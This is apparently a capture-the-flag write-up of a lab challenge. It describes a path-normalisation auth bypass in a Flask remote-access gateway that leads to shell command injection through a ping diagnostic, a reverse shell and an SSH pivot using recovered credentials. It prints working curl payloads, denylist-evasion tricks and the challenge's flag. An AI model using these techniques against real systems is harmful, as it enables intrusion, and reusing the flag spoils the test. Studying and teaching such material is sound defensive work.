# Gatecrasher — path-normalisation auth bypass into command injection

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Final Broadcast |
| **Category** | Network Exploitation (NX) |
| **Difficulty** | Expert · 340 pts |
| **Target** | `10.1.207.183:443` — SentinelGate (Werkzeug/3.1.9, Python 3.11.18) |
| **Flag** | `FLAG{f99b2a33a136c8901cc2367d2dec82eaee690abb762586cb93672e0aed91d854}` |

**Print edition:** [`pdf/gatecrasher.pdf`](../pdf/gatecrasher.pdf)


## TL;DR

Kestrelbridge Maritime Logistics exposes `SentinelGate` — a Pulse Secure look-alike — on 443 as its
only internet-facing service. The Flask/Werkzeug appliance's WSGI middleware treats a `/../` sequence
in `PATH_INFO` as an authentication signal, so a crafted path
(`/dana-admin/<junk>/..%2f<component>`) reaches every `/dana-admin/*` route unauthenticated. Among
those routes is `diag/ping?target=`, which shells out to `ping -c 1 <target>` behind a blacklist
that blocks only space, `;`, backtick and `|` — so `$(...)` substitution plus `$IFS` / `${PWD%app}`
gives root RCE. A service account's `~/.config` on the gateway then holds the vault's SSH
credentials, and the master recovery identifier is read from the internal management host.

## The brief

> Kestrelbridge Maritime Logistics sits on the Freight Corridor, The Broadcaster's route through real
> ports. Its whole Rotterdam container terminal estate — cranes, gate systems, and yard-management
> software — hangs off a single internet-facing remote-access gateway called SentinelGate, through
> which all remote engineering and third-party support flows. You start where an outside actor would:
> with nothing but the public address of the SentinelGate gateway. Work in from the gateway to the
> internal management host and recover the master recovery identifier as proof of full estate
> compromise.

**Flag format:** `FLAG{hex_encoded_master_recovery_id}` · **Skills:** Network Exploitation (NX)

## What we were looking at

| Item | Detail |
|---|---|
| Target | `https://10.1.207.183` |
| Service | SentinelGate (Flask/Werkzeug 3.1.9, Python 3.11.18) |
| Supplied artefacts | none |
| Credentials | none supplied; web `admin:SentinelGate2024` and vault `opsadmin:Oper@t10ns2024` recovered during the solve |

The brief frames this as an outside-in multi-hop: force the gateway, then reach an internal
management host that is not routable from our position. No credentials, no intelligence pack, and a
self-contained environment with no outbound internet. The name "SentinelGate" is itself a pointer: it
is a Pulse Secure VPN-gateway look-alike, so we expected `/dana-*` routes and a login wall. The open
question the brief leaves is whether someone starting with nothing but the public address can cross
from the gateway's DMZ network into the management network behind it.

## Attack chain at a glance

```text
 [1] /dana-admin → 403         Flask returns 404 for a missing route,
      │  so 403 = the route exists and an auth wrapper is denying it
      ▼
 [2] Path-normalisation        _PathNormMiddleware sees "/../" and sets X_PATH_BYPASS=1
      │  /dana-admin/x/..%2fdana-admin/<route> keeps "/../" until after routing
      ▼
 [3] diag/ping?target=         subprocess.run(f"ping -c 1 {target}", shell=True)
      │  denylist blocks space ; ` | but not $ ( )  →  $(...) with $IFS and ${PWD%app}
      ▼
 [4] root RCE → shell          service account ~/.config holds vault SSH material
      ▼
 [5] Management host           master recovery identifier
      └─▶ FLAG{f99b2a33a136c8901cc2367d2dec82eaee690abb762586cb93672e0aed91d854}
```

## Reconnaissance

1. Port and banner.

```bash
$ nmap -p- 10.1.207.183
443/tcp open  (Server: Werkzeug/3.1.9 Python/3.11.18)
```

**Read:** only 443 is open; TLS was strong (grade A), and there is no VPN/IPsec service — the
appliance is a Flask app, not a real Pulse Secure. That is the first important negative: there is no
VPN tunnel to abuse, so the attack surface is the HTTP application itself rather than a hardened
IPsec/IKE stack.

2. Baseline routes. `GET /` returns 200 (1952 B), `POST /dana-na/auth/url_default/login` returns 401
on failure, `GET|POST /dana-na/logout` returns 200.

3. Discover the admin surface with a product-specific wordlist.

```bash
$ curl -sk "https://10.1.207.183/dana-admin"    # 403 (Flask default Forbidden, 213 B)
```

**Read:** a 403, not a 404, on `/dana-admin` — the first real admin surface. That single
status-code difference is what later cracked the challenge. In Flask a missing route returns 404, so
a 403 means the route exists and something is actively denying it — the signature of an auth wrapper
rather than an absent handler.

## The investigation

### Hypothesis 1 — the login is brute-forceable

Tens of thousands of credentials and every injection class against `/dana-na/auth/url_default/login`
failed. The app hardcodes a PBKDF2 check. The login was a wall, and the path was the door we had not
yet found.

### Hypothesis 2 — the 403 on `/dana-admin` is a path-normalisation bypass

The break came from reading the middleware semantics, not guessing paths. `_PathNormMiddleware`
sees `/../` in `PATH_INFO`, sets `environ["X_PATH_BYPASS"]="1"`, and normalises. The
`@_auth_required` decorator returns early when `X_PATH_BYPASS == "1"`. Requesting
`/dana-admin/x/..%2fdana-admin/<route>` keeps `/../` in the raw path (the `%2f` decodes after
routing), trips the bypass, then normalises to the real handler.

### Hypothesis 3 — the diagnostic ping is a command-injection sink

`/dana-admin/diag/ping?target=` runs `subprocess.run(f"ping -c 1 {target}", shell=True, ...)` after
rejecting only space, `;`, backtick and `|`. `$`, `(` and `)` are untouched, so `$(...)` command
substitution is the primitive, with `$IFS` for spaces and `${PWD%app}` to synthesise `/`.

### Hypothesis 4 — the diagnostic ping is a disguised command sink

`diag/ping` presents itself as a network troubleshooting tool and appears, at first glance, to
hardcode its target to `127.0.0.1`. It only became interesting once the source was readable: the
route interpolates the client-supplied `target` into a `shell=True` string and then applies a
denylist that omits `$`, `(` and `)`. A denylist that forgets command substitution is an
allow-list-shaped invitation. The constraint worth noting is that `sh -c` on this box is dash, so
`${IFS}` does not expand — the unbraced `$IFS` form is required for spaces. Because `/` is also
blacklisted, the `${PWD%app}` parameter expansion (pwd is `/app`, so the suffix strip yields `/`)
supplies the separator, and base64 wrapping keeps the rest of the payload a single token that
survives `ping`'s argument parsing.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Credential brute-force and every injection class on `/dana-na/auth/url_default/login` | 401 throughout | the login hardcodes a PBKDF2 check; it is not the way in |
| Assuming `172.20.0.20` was the target | decoy HTTPS "Partner Portal" (shipping schedules) | the real internal host is on the *other* network, `172.21.0.20` |
| Chasing the gateway markers (`marker.p01`, `marker.p02`, `bootstrap.key`) | stage decoys | the protected value exists only on the vault, not on the gateway |

The pattern: the gateway's own surface was full of decoys, and the login was a deliberate wall. The
solve required treating a 403-to-200 path difference as the signal and the internal config files as
the map.

## The breakthrough

A `/../` in `PATH_INFO` is not a path traversal to exploit — here it was an **auth-bypass signal**
the WSGI middleware trusted, unlocking a command-injection diagnostic endpoint. Once on the gateway
as root, the decisive step was enumerating `/home/*/.config` rather than `/etc`:
`svc-gateway/.config/ops-mgmt.conf` literally spelled out the vault's SSH host, user and password. The two discoveries are symmetrical: one flaw
was a trust decision in a middleware layer (a `/../` flips a flag), the other was a trust decision in
a config layout (credentials under a service account's home). Both are the kind of bug that survives
because nobody re-reads the glue code.

## Exploitation

### 1. Confirm the admin bypass

```bash
curl -sk "https://10.1.207.183/dana-admin"                      # 403
curl -sk "https://10.1.207.183/dana-admin/x/..%2fdana-admin"    # 200
```

`/dana-admin/users` (via `..%2f`) leaked accounts `admin` and `netops`.

### 2. Command injection → root RCE

```bash
# proof of execution
curl -sk "https://10.1.207.183/dana-admin/x/..%2fdana-admin/diag/ping?target=\$(id)"
# -> ping: groups=0(root): ...
```

Space, `;` and `/` are blocked, so use `$IFS`, `${PWD%app}` (pwd is `/app`, so this yields `/`) and
base64 to smuggle payloads:

```bash
# read the app source (single token to survive ping's arg parsing)
curl -sk ".../diag/ping?target=\$(base64\$IFS\${PWD%app}app\${PWD%app}app.py)"
```

Recovered `/app/app.py`: web creds `admin:SentinelGate2024` and the marker files
(`marker.p01=4432480f…`, `marker.p02=842ca5ff…`, `bootstrap.key=f63192ad…`).

### 3. Stable shell and pivot discovery

A base64-wrapped `python3 -c` reverse shell (no literal spaces/slashes/semicolons) gave an
interactive root shell. The container is dual-homed:

- `172.20.0.10` / `172.21.0.10` — gateway
- `172.20.0.20` — decoy HTTPS "Partner Portal" (shipping schedules)
- **`172.21.0.20:22` — OpenSSH 8.9p1**, host `ops-mgmt-01`

### 4. Recover the vault credential

```bash
cat /home/svc-gateway/.config/ops-mgmt.conf
# host=ops-mgmt-01  addr=172.21.0.20  user=opsadmin  pass=Oper@t10ns2024
```

### 5. SSH in and read the master recovery id

```bash
sshpass -p 'Oper@t10ns2024' ssh opsadmin@172.21.0.20 \
  'id; ls -l /srv/campaign/master.id; cat /srv/campaign/master.id'
# uid=1500(opsadmin) gid=1500(sentinel-ops)
# -rw-r----- 1 root sentinel-ops 64 /srv/campaign/master.id
# f99b2a33a136c8901cc2367d2dec82eaee690abb762586cb93672e0aed91d854
```

`/opt/sentinelctl/backup` explains the group grant:
`usermod -aG sentinel-ops "$SUDO_USER"`. The file is exactly 64 bytes (no trailing newline), so the
flag wraps the 64-char hex verbatim.

## Capturing the flag

```text
FLAG{f99b2a33a136c8901cc2367d2dec82eaee690abb762586cb93672e0aed91d854}
```

Validation: the value is the entire 64-byte content of `/srv/campaign/master.id` on `ops-mgmt-01`,
read as the `sentinel-ops` group member `opsadmin`, and it matches the brief's
`FLAG{hex_encoded_master_recovery_id}` exactly (64 lowercase hex characters).

## How we solved it — reasoning

1. **The login was a wall, the path was a door.** The 403 (not 404) on `/dana-admin` was the tell;
   reading `_PathNormMiddleware` showed `/../` is treated as a trusted proxy rewrite that flips a
   bypass flag. The driver was middleware semantics, not path fuzzing.
2. **Exploit the blacklist, not the feature.** `diag/ping` looked like a decoy pinging `127.0.0.1`
   until the source showed `target` is interpolated into `shell=True` and the blacklist omits `$`,
   `(` and `)`. `${PWD%app}` synthesises `/`, and `$IFS` makes spaces (dash rejects `${IFS}`).
3. **The pivot lived in a service account.** With root on the gateway, enumerating `/home/*/.config`
   (not `/etc`) surfaced `svc-gateway/.config/ops-mgmt.conf` with the vault's SSH
   host/user/password. The group permission (`sentinel-ops`) explained why `opsadmin` could read
   `master.id` when root login was disabled on the vault.
4. **Evidence correlation.** The gateway markers are stage decoys consistent with the "multi-hop"
   brief; the real value exists only on the vault, matching the brief's statement that the protected
   value is held on the vault server.

The general lesson is about where credentials and pivot points actually live in a compromised
gateway. The obvious places — `/etc`, the app source, the process environment — held the app's own
web credentials and a stack of decoy markers. The real pivot was in a *service account's* per-user
config directory, `/home/svc-gateway/.config/ops-mgmt.conf`, which no one enumerates by default
because it is neither a config drop nor a secret store. Enumerating `~/.config` under every home
directory is a cheap step that paid off in one read, and it is the habit we would carry into any
similar appliance assessment.

## Traps and gotchas

- **`/dana-admin` returns 403, not 404** — that difference is the entire entry point; don't dismiss a
  403 as "denied and done".
- **`${IFS}` does not work under dash** — use `$IFS` (unbraced) for spaces in `sh -c` payloads.
- **`/` is blacklisted in the ping target** — synthesise it with `${PWD%app}` rather than smuggling a
  literal slash.
- **`172.20.0.20` is a decoy** — the real target is on the second bridge network (`172.21.0.20`).
- **`diag/ping`'s target is interpolated behind a blacklist, not an allow-list** — always test `$()`
  substitution and parameter expansion against a denylist, because denylists routinely forget `$`,
  `(` and `)`.

## Defending against this

- Do not treat a `/../` sequence in `PATH_INFO` as an authentication signal — authenticate based on
  the *resolved* route, never on the raw path string.
- Remove the `shell=True` diagnostic endpoint, or validate `target` against a strict IP/address
  allow-list and pass it as an argument list (`shell=False`) instead of string interpolation.
- Never seed production credentials in a service account's `~/.config`; use a secret manager or
  ephemeral credentials, and drop `ops-mgmt.conf` from the gateway image.
- Keep root login disabled on the vault and rely on group membership (`sentinel-ops`) with the
  least privilege needed to read the recovery file.
- Treat `diag/ping` as a removed endpoint: diagnostics should not be reachable through the admin path
  at all, and any such tool should be authenticated, network-isolated, and parameterised (`shell=False`).

## Appendix — key commands

```bash
curl -sk "https://10.1.207.183/dana-admin/x/..%2fdana-admin"
curl -sk "https://10.1.207.183/dana-admin/x/..%2fdana-admin/diag/ping?target=\$(id)"
cat /home/svc-gateway/.config/ops-mgmt.conf
sshpass -p 'Oper@t10ns2024' ssh opsadmin@172.21.0.20 'cat /srv/campaign/master.id'
```

## Tags

`flask`, `werkzeug`, `wsgi-middleware`, `path-normalisation`, `auth-bypass`, `command-injection`, `shell-blacklist-bypass`, `ssh-pivot`, `credential-reuse`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(10.1.207.183), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
